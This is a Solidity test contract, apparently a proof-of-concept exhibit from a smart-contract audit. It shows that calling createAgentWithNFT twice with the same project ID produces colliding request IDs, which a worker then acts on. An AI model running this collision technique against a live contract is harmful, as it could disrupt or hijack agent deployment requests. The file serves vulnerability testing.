// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_205_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address victim = address(0xBEEF);
        nft.mint(victim, 1);
        nft.mint(victim, 2);

        bytes32 pid = keccak256("collision-project");
        string memory prop = "base64Proposal";
        string memory url1 = "server1";
        string memory url2 = "server2";

        vm.prank(victim);
        bytes32 req1 = blueprint.createAgentWithNFT(pid, prop, address(0), url1, 1);

        bytes32 req2;
        bool ok;
        vm.prank(victim);
        try blueprint.createAgentWithNFT(pid, prop, address(0), url2, 2) returns (bytes32 r) {
            req2 = r;
            ok = true;
        } catch {
            ok = false;
        }

        assertTrue(ok, "second NFT-gated createAgent reverted; no requestID collision");
        assertEq(req1, req2, "requestIDs did not collide");

        address worker = address(0xCAFE);
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, req1);
    }
}
